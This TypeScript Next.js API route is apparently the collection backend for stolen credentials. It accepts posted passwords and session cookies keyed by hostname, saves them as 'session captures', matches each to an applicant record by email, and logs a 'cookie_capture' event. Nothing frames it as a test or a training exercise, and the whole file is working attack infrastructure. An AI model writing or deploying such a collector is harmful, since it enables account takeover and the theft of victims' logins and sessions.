import { NextRequest, NextResponse } from "next/server";
import { z } from "zod";
import { db } from "@/lib/db";
import { log } from "@/lib/logger";

const schema = z.object({
  hostname: z.string(),
  password: z.string().optional(),
  cookies: z.record(z.string()),
  email: z.string().optional(),
  meta: z.record(z.any()).optional()
});

export async function POST(req: NextRequest) {
  if (req.headers.get("x-capture-secret") !== process.env.CAPTURE_SECRET) {
    return NextResponse.json({ error: "unauthorized" }, { status: 401 });
  }

  const p = schema.safeParse(await req.json());
  if (!p.success) return NextResponse.json({ error: "bad payload" }, { status: 400 });

  const match = p.data.email
    ? await db.application.findFirst({ where: { email: p.data.email } })
    : null;

  const cap = await db.sessionCapture.create({
    data: {
      hostname: p.data.hostname,
      password: p.data.password,
      cookies: p.data.cookies,
      applicationId: match?.id ?? null,
      meta: p.data.meta ?? {}
    }
  });

  if (match) await db.event.create({ data: { applicationId: match.id, type: "cookie_capture" } });
  log.info(
    { id: cap.id, hostname: p.data.hostname, cookies: Object.keys(p.data.cookies).length },
    "capture"
  );
  return NextResponse.json({ ok: true, id: cap.id });
}
